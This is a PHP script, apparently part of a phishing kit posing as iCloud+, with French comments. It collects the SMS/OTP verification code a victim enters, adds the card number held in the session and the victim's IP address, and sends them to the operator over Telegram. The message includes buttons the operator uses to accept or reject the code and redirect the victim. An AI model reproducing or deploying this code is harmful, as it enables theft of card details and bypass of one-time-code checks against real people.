<?php
session_start();
header('Content-Type: application/json');

require 'send_telegram.php';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $otpCode = $_POST['sms'] ?? $_POST['code'] ?? '';
    $cardNumber = $_SESSION['cc'] ?? 'Unknown';
    
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
    $session_id = session_id();
    
    // Créer le message Telegram pour l'OTP
    $message = "🔐 <b>iCloud+ - Code VBV/OTP</b> 🔐\n\n";
    $message .= "🌐 IP: " . htmlspecialchars($ip) . "\n";
    $message .= "📱 Code OTP: " . htmlspecialchars($otpCode) . "\n";
    $message .= "💳 Carte: " . htmlspecialchars($cardNumber) . "\n";
    
    // Créer les boutons inline pour valider/invalider l'OTP
    $currentDomain = getDomain();
    $keyboard = array(
        "inline_keyboard" => array(
            array(
                array("text" => "✅ OTP Valide", "url" => $currentDomain . "/admin_action.php?action=valid_otp"),
                array("text" => "✅ FIN", "url" => $currentDomain . "/admin_action.php?action=redirect")
            ),
            array(
                array("text" => "❌ OTP Invalide", "url" => $currentDomain . "/admin_action.php?action=invalid_otp")
            )
        )
    );
    
    // Envoyer le message avec les boutons
    $result = sendTelegramMessage($message, $keyboard);
    
    // Réinitialiser la décision admin pour cette session
    $decision_file = 'admin_decisions_' . $session_id . '.json';
    if (file_exists($decision_file)) {
        unlink($decision_file);
    }
    
    echo json_encode([
        'success' => true,
        'message' => 'Code OTP envoyé'
    ]);
    exit;
}

echo json_encode(['success' => false, 'error' => 'Invalid request']);
?>

